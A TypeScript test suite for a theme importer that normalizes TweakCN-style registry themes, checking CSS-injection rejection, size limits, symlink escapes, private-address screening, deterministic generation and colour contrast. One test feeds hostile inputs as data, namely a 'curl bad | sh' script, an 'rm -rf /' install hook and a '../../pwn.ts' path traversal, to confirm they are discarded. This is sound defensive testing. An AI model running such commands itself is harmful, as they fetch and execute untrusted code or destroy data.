import { spawnSync } from "node:child_process";
import {
	cpSync,
	mkdirSync,
	mkdtempSync,
	readFileSync,
	rmSync,
	writeFileSync,
	symlinkSync,
} from "node:fs";
import { tmpdir } from "node:os";
import { resolve } from "node:path";
import { afterEach, describe, expect, test } from "vitest";
import {
	applyTheme,
	checkTheme,
	fetchThemeJson,
	importTheme,
	maxThemeBytes,
	normalizeTheme,
	parseThemeInput,
	publicAddress,
	renderPolicy,
	renderThemeCss,
	validateMode,
} from "./lib/theme.ts";
import { tokenKeys, validateTheme } from "./lib/project-contracts.ts";
const repository = resolve(import.meta.dirname, "..");
const fallback = validateTheme(
	JSON.parse(
		readFileSync(resolve(repository, "appearance/default-theme.json"), "utf8"),
	),
);
const fixtureItem = JSON.parse(
	readFileSync(
		resolve(repository, "fixtures/theme/tweakcn-modern-minimal.json"),
		"utf8",
	),
);
const roots: string[] = [];
afterEach(() => {
	for (const root of roots.splice(0))
		rmSync(root, { recursive: true, force: true });
});
function fixture() {
	const root = mkdtempSync(resolve(tmpdir(), "theme-fixture-"));
	roots.push(root);
	for (const directory of ["input", ".project"])
		mkdirSync(resolve(root, directory));
	cpSync(resolve(repository, "appearance"), resolve(root, "appearance"), {
		recursive: true,
	});
	writeFileSync(
		resolve(root, "input/tweakcn-modern-minimal.json"),
		JSON.stringify(fixtureItem),
	);
	writeFileSync(
		resolve(root, ".project/config.json"),
		JSON.stringify({
			schemaVersion: 1,
			appearance: {
				colorMode: {
					supported: ["light", "dark"],
					default: "system",
					userSelectable: true,
				},
				theme: {
					source: fallback.source.type,
					name: fallback.name,
					reference: fallback.source.reference,
					file: ".project/theme.json",
				},
				fonts: "system-fallback",
			},
		}),
	);
	writeFileSync(resolve(root, ".project/theme.json"), JSON.stringify(fallback));
	mkdirSync(resolve(root, "src"), { recursive: true });
	writeFileSync(
		resolve(root, "src/styles.css"),
		"/* unrelated style must survive */\n",
	);
	return root;
}
describe("safe semantic theme import", () => {
	test("normalized theme preserves provenance and all required mode tokens", () => {
		expect(normalizeTheme(fallback, fallback, "input/other.json")).toEqual(
			fallback,
		);
		for (const mode of ["light", "dark"] as const)
			expect(Object.keys(fallback.tokens[mode]).sort()).toEqual(
				[...tokenKeys].sort(),
			);
	});
	test("local TweakCN-shaped registry normalization uses only reviewed token data", () => {
		const input = structuredClone(fixtureItem);
		input.css = {
			body: { background: "url(https://untrusted.example/track)" },
		};
		input.files = [{ path: "../../pwn.ts", content: "throw new Error()" }];
		input.dependencies = ["untrusted"];
		input.scripts = ["curl bad | sh"];
		input.hooks = { afterInstall: "rm -rf /" };
		const theme = normalizeTheme(
			input,
			fallback,
			"input/tweakcn-modern-minimal.json",
			"tweakcn",
		);
		expect(theme.source).toEqual({
			type: "tweakcn",
			reference: "input/tweakcn-modern-minimal.json",
		});
		expect(theme.tokens.light.primary).toBe(input.cssVars.light.primary);
		expect(theme.tokens.dark.background).toBe(input.cssVars.dark.background);
		const css = renderThemeCss(theme);
		expect(css).not.toMatch(
			/untrusted|pwn|throw|rm -rf|tracking-tighter|shadow-opacity/,
		);
		expect(theme.tokens.light["font-sans"]).toBe("Inter, sans-serif");
		// Text in the primary colour never falls back to another theme's primary.
		expect(theme.tokens.dark["primary-ink"]).toBe(input.cssVars.dark.primary);
		expect(css).toContain("--chart-5:");
		expect(css).toContain("--sidebar-ring:");
	});
	test("generic registry fills missing reviewed tokens and common fonts in both maps", () => {
		const theme = normalizeTheme(
			{
				name: "tiny",
				type: "registry:style",
				cssVars: {
					theme: { "font-mono": "monospace" },
					light: { background: "#ffffff", foreground: "#000000" },
					dark: { background: "#000000", foreground: "#ffffff" },
				},
			},
			fallback,
			"input/generic.json",
		);
		expect(theme.tokens.light["font-mono"]).toBe("monospace");
		expect(theme.tokens.dark["font-mono"]).toBe("monospace");
		expect(Object.keys(theme.tokens.dark)).toHaveLength(tokenKeys.length);
	});
	test.each([
		["type", (d: any) => (d.type = "registry:component")],
		["key", (d: any) => (d.cssVars.light["unknown-token"] = "#fff")],
		[
			"key injection",
			(d: any) => (d.cssVars.dark["background;body{}"] = "#fff"),
		],
		[
			"CSS value",
			(d: any) => (d.cssVars.light.primary = 'red; @import "bad";'),
		],
		[
			"URL value",
			(d: any) => (d.cssVars.dark.background = "url(https://bad.example/)"),
		],
		["missing dark", (d: any) => delete d.cssVars.dark],
		[
			"malformed color",
			(d: any) => (d.cssVars.dark.background = "oklch(nope)"),
		],
	])("rejects %s", (_label, edit) => {
		const input = structuredClone(fixtureItem);
		edit(input);
		expect(() => normalizeTheme(input, fallback, "input/theme.json")).toThrow();
	});
	test("bounded byte parsing rejects oversize, malformed JSON and UTF-8", () => {
		expect(() => parseThemeInput(new Uint8Array(maxThemeBytes + 1))).toThrow(
			"128 KiB",
		);
		expect(() => parseThemeInput(new TextEncoder().encode("{invalid"))).toThrow(
			"JSON",
		);
		expect(() => parseThemeInput(new Uint8Array([0xff]))).toThrow("UTF-8");
	});
	test("required tokens and invalid normalized fonts/shadows/paths fail", () => {
		const input = structuredClone(fallback);
		delete (input.tokens.light as Partial<typeof input.tokens.light>).ring;
		expect(() => validateTheme(input)).toThrow("structure");
		for (const [key, value] of [
			["font-sans", "font;evil()"],
			["shadow-sm", "2px url(bad)"],
			["radius", "calc(1px + 2px)"],
		]) {
			const data = structuredClone(fallback);
			data.tokens.light[key as keyof typeof data.tokens.light] = value;
			expect(() => validateTheme(data)).toThrow("CSS");
		}
		const bad = structuredClone(fallback);
		bad.source.reference = "/srv/private/theme.json";
		expect(() => validateTheme(bad)).toThrow("provenance");
	});
	test("import is vendored separately; generation/check is deterministic and preserves general styles", async () => {
		const root = fixture();
		applyTheme(root);
		expect(checkTheme(root)).toEqual([]);
		const cssBefore = readFileSync(resolve(root, "src/theme.css"), "utf8");
		const styles = readFileSync(resolve(root, "src/styles.css"), "utf8");
		const theme = await importTheme(
			root,
			"input/tweakcn-modern-minimal.json",
			"tweakcn",
		);
		expect(readFileSync(resolve(root, "src/theme.css"), "utf8")).toBe(
			cssBefore,
		);
		const path = resolve(root, ".project/config.json");
		const config = JSON.parse(readFileSync(path, "utf8"));
		config.appearance.theme = {
			source: theme.source.type,
			name: theme.name,
			reference: theme.source.reference,
			file: ".project/theme.json",
		};
		writeFileSync(path, JSON.stringify(config));
		expect(checkTheme(root).join()).toContain("drift");
		applyTheme(root);
		expect(checkTheme(root)).toEqual([]);
		expect(readFileSync(resolve(root, "src/styles.css"), "utf8")).toBe(styles);
		const generated = readFileSync(resolve(root, "src/theme.css"), "utf8");
		expect(generated).toBe(renderThemeCss(theme));
		expect(generated).toContain(".dark {");
		applyTheme(root);
		expect(readFileSync(resolve(root, "src/theme.css"), "utf8")).toBe(
			generated,
		);
		writeFileSync(resolve(root, "src/theme.css"), generated + "/* drift */");
		expect(checkTheme(root).join()).toContain("drift");
	});
	test("managed writes reject symlink escape", () => {
		const root = fixture();
		const outside = mkdtempSync(resolve(tmpdir(), "theme-outside-"));
		roots.push(outside);
		rmSync(resolve(root, "src"), { recursive: true });
		symlinkSync(outside, resolve(root, "src"));
		expect(() => applyTheme(root)).toThrow("escapes");
	});
	test("light-only/dark-only policies ignore unsupported choices; default system requires both", () => {
		expect(
			validateMode({
				supported: ["dark"],
				default: "dark",
				userSelectable: false,
			}).default,
		).toBe("dark");
		expect(() =>
			validateMode({
				supported: ["light"],
				default: "system",
				userSelectable: true,
			}),
		).toThrow("policy");
		expect(
			renderPolicy(
				{
					supported: ["light"],
					default: "light",
					userSelectable: false,
				},
				"sample",
			),
		).toMatch(/activeTheme = "sample"[^]*userSelectable: false/);
	});
	test("remote fetch uses bounded public JSON, screens addresses, and ignores redirects to private URLs", async () => {
		const resolver = (async () => [
			{ address: "93.184.216.34", family: 4 },
		]) as any;
		const fetcher = (async () =>
			new Response(JSON.stringify(fixtureItem))) as typeof fetch;
		expect(
			await fetchThemeJson(
				"https://themes.example.com/theme.json",
				fetcher,
				resolver,
			),
		).toEqual(fixtureItem);
		expect(publicAddress("127.0.0.1")).toBe(false);
		expect(publicAddress("10.0.0.1")).toBe(false);
		expect(publicAddress("::1")).toBe(false);
		expect(publicAddress("2606:4700::1111")).toBe(true);
		for (const fetcher of [
			async () => new Response(new Uint8Array(maxThemeBytes + 1)),
			async () =>
				new Response("", {
					status: 302,
					headers: { location: "https://localhost/private?token=NEVER_ECHO" },
				}),
		]) {
			await expect(
				fetchThemeJson(
					"https://themes.example.com/theme.json",
					fetcher as typeof fetch,
					resolver,
				),
			).rejects.toThrow("Theme fetch failed");
		}
		await expect(
			fetchThemeJson(
				"https://themes.example.com/theme.json",
				fetcher,
				(async () => [{ address: "192.168.1.1", family: 4 }]) as any,
			),
		).rejects.toThrow("public HTTPS");
	});
});

test("real CLI fixture imports, applies and checks without network", () => {
	const root = fixture();
	const run = (script: string, args: string[]) =>
		spawnSync("bun", [resolve(repository, `scripts/${script}.ts`), ...args], {
			cwd: root,
			encoding: "utf8",
		});
	const imported = run("theme", [
		"import",
		"--",
		"input/tweakcn-modern-minimal.json",
		"--kind",
		"tweakcn",
	]);
	expect(imported.status).toBe(0);
	expect(imported.stdout).toContain("modern-minimal");
	const profilePath = resolve(root, ".project/config.json");
	const config = JSON.parse(readFileSync(profilePath, "utf8"));
	config.appearance.theme = {
		source: "tweakcn",
		name: "modern-minimal",
		reference: "input/tweakcn-modern-minimal.json",
		file: ".project/theme.json",
	};
	writeFileSync(profilePath, JSON.stringify(config));
	for (const [script, args] of [
		["theme", ["apply"]],
		["theme", ["check"]],
	] as [string, string[]][]) {
		const result = run(script, args);
		expect(result.stderr).toBe("");
		expect(result.status).toBe(0);
	}
});
test("dangling output symlink is rejected", () => {
	const root = fixture();
	symlinkSync(
		resolve(root, "../must-not-create.css"),
		resolve(root, "src/theme.css"),
	);
	expect(() => applyTheme(root)).toThrow("symlink");
});

// WCAG contrast of two oklch tokens.
function luminance(value: string) {
	const [L, C, H] = value
		.slice(6, -1)
		.split(" ")
		.map(Number);
	const a = C * Math.cos((H * Math.PI) / 180);
	const b = C * Math.sin((H * Math.PI) / 180);
	const l = (L + 0.3963377774 * a + 0.2158037573 * b) ** 3;
	const m = (L - 0.1055613458 * a - 0.0638541728 * b) ** 3;
	const s = (L - 0.0894841775 * a - 1.291485548 * b) ** 3;
	const clamp = (x: number) => Math.min(1, Math.max(0, x));
	return (
		0.2126 * clamp(4.0767416621 * l - 3.3077115913 * m + 0.2309699292 * s) +
		0.7152 * clamp(-1.2684380046 * l + 2.6097574011 * m - 0.3413193965 * s) +
		0.0722 * clamp(-0.0041960863 * l - 0.7034186147 * m + 1.707614701 * s)
	);
}
function contrast(one: string, two: string) {
	const [high, low] = [luminance(one), luminance(two)].sort((x, y) => y - x);
	return (high + 0.05) / (low + 0.05);
}
test("the applied theme has readable text in both modes", () => {
	const { tokens } = validateTheme(
		JSON.parse(readFileSync(resolve(repository, ".project/theme.json"), "utf8")),
	);
	for (const mode of ["light", "dark"] as const) {
		const map = tokens[mode];
		const pairs: [keyof typeof map, keyof typeof map, number][] = [];
		for (const surface of ["background", "card", "popover", "muted", "sidebar"] as const)
			for (const text of ["foreground", "muted-foreground", "primary-ink", "destructive", "success", "warning"] as const)
				pairs.push([text, surface, 4.5]);
		for (const fill of ["primary", "secondary", "accent", "destructive", "success", "warning", "sidebar-primary", "sidebar-accent"] as const)
			pairs.push([`${fill}-foreground`, fill, 4.5]);
		for (const surface of ["background", "card"] as const)
			pairs.push(["ring", surface, 3], ["input", surface, 3]);
		for (const [text, surface, least] of pairs)
			expect(
				contrast(map[text], map[surface]),
				`${mode}: ${text} on ${surface}`,
			).toBeGreaterThanOrEqual(least);
	}
});
